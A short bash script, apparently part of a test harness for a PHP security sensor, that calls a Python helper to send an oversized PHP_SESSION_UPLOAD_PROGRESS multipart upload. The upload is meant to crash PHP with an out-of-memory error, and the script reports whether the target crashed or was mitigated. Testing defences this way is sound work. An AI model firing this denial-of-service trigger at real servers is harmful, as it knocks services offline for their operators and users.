#!/bin/bash
# PHP2Shell-shape multipart with huge PHP_SESSION_UPLOAD_PROGRESS value.
# Triggers OOM in PHP's multipart processing (fires _zend_bailout).
#
# Verdicts the script prints:
#   CRASHED   — OOM-fatal-error body served (no mitigation)
#   CLEAN     — normal upload-form body (php2shell block prevented the OOM)
#   MITIGATED — 5xx or empty response (worker SIGKILLed by php_sensor
#               before it could flush its own response)
#
# Run on ATTACKER.  Resolves trigger-OOM.py relative to this script.
set -eu
HERE="$(cd "$(dirname "$0")" && pwd)"
TARGET_HOST="${1:-192.0.2.5}"
SIZE_MB="${2:-12}"
exec python3 "${HERE}/trigger-OOM.py" --host "$TARGET_HOST" --size $((SIZE_MB*1024*1024))
